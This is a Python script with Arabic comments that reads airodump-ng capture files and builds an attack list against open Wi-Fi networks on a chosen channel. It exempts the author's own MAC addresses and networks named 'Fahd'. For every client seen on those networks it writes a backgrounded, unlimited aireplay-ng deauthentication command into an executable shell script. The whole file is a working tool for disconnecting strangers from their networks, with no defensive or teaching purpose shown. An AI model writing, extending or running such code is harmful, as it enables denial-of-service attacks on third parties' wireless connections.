#!/usr/bin/env encoding="utf-8"
import os
import re
import glob

# القائمة البيضاء الصارمة لحماية أجهزتك الشخصية من القذف كلياً
MY_WHITELIST_MACS = ["AA:BB:CC:DD:EE:FF", "11:22:33:44:55:66", "E4:67:1E:9C:90:2F"]

def append_to_v3_strike_list(target_dir, command_line):
    """حقن الأوامر الجراحية الصافية داخل ملف هجوم الإصدار الثالث المتراكم الصامد للأبد"""
    strike_file_path = os.path.join(target_dir, "v3_strike_list.sh")
    if not os.path.exists(strike_file_path):
        try:
            with open(strike_file_path, "w", encoding="utf-8") as f:
                f.write("#!/bin/bash\n# [لوحة قذائف وقنابل الفصل الجراحية للإصدار الثالث V3.0.0]\n\n")
            os.chmod(strike_file_path, 0o755)
        except: pass
            
    try:
        if os.path.exists(strike_file_path):
            with open(strike_file_path, "r", encoding="utf-8") as f_chk:
                if command_line in f_chk.read(): return
        with open(strike_file_path, "a", encoding="utf-8") as f_app:
            f_app.write(f"{command_line}\n")
    except: pass

def process_live_csv_and_attack(csv_path, target_channel, mon_attack, ssh_exec_dummy, attacked_pairs, attacked_bssids_general_dummy, discovered_aps):
    """
    [🔷 موديول الحاصد الشامل V3.0.0]: التهام كافّة الملفات المتراكمة بأثر رجعي، 
    استثناء WPA/WEP وشبكات Fahd الصامت، وصياغة الأوامر القياسية المباشرة للأكسس
    """
    if not os.path.exists(csv_path): return
    target_dir = os.path.dirname(csv_path)
    
    try:
        is_station_section = False
        with open(csv_path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if not line: continue
                if "Station MAC" in line: is_station_section = True; continue
                
                # استخراج الماكات وتوحيد الحروف الكبيرة الصارمة المطابقة للنواة والـ MediaTek حتماً
                macs = [m.upper() for m in re.findall(r'(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}', line)]
                
                if not is_station_section:
                    if len(macs) < 1: continue
                    bssid = macs[0]
                    if bssid in MY_WHITELIST_MACS: continue
                    
                    parts = [p.strip() for p in line.split(",")]
                    channel_match = False
                    for p in parts:
                        if p == str(target_channel): channel_match = True; break
                    if not channel_match: continue
                    
                    privacy = line.lower()
                    ssid = "[Hidden Network]"
                    if len(parts) > 13:
                        for i in range(13, len(parts)):
                            if parts[i] and not parts[i].replace(".","").strip().isdigit() and ":" not in parts[i]:
                                ssid = parts[i].strip('"\''); break
                                
                    # [✔️] الفلترة العسكرية الصارمة: استثناء شبكات فهد والشبكات المشفرة (WPA/WEP) كلياً من المنبع وحظر تسجيلها
                    if "fahd" in ssid.lower() or "فهد" in ssid: continue
                    if "wpa" in privacy or "wep" in privacy: continue
                    
                    discovered_aps[bssid] = ssid
                else:
                    if len(macs) < 2: continue
                    client_mac = macs[0]
                    bssid_target = macs[1]
                    
                    if client_mac in MY_WHITELIST_MACS or bssid_target in MY_WHITELIST_MACS: continue
                    
                    if bssid_target in discovered_aps:
                        pair_key = f"{client_mac}->{bssid_target}"
                        
                        if pair_key not in attacked_pairs:
                            attacked_pairs.add(pair_key)
                            target_ssid = discovered_aps[bssid_target]
                            
                            # [✔️] توليد وصياغة السطر النصي الصافي والناجح 100% عتادياً عندك بملف الهجوم المباشر
                            raw_direct_cmd = f"nohup aireplay-ng -0 0 -a {bssid_target} -c {client_mac} {mon_attack} --ignore-negative-one >/dev/null 2>&1 & # الشبكة المستهدفة: {target_ssid}"
                            append_to_v3_strike_list(target_dir, raw_direct_cmd)
    except: pass
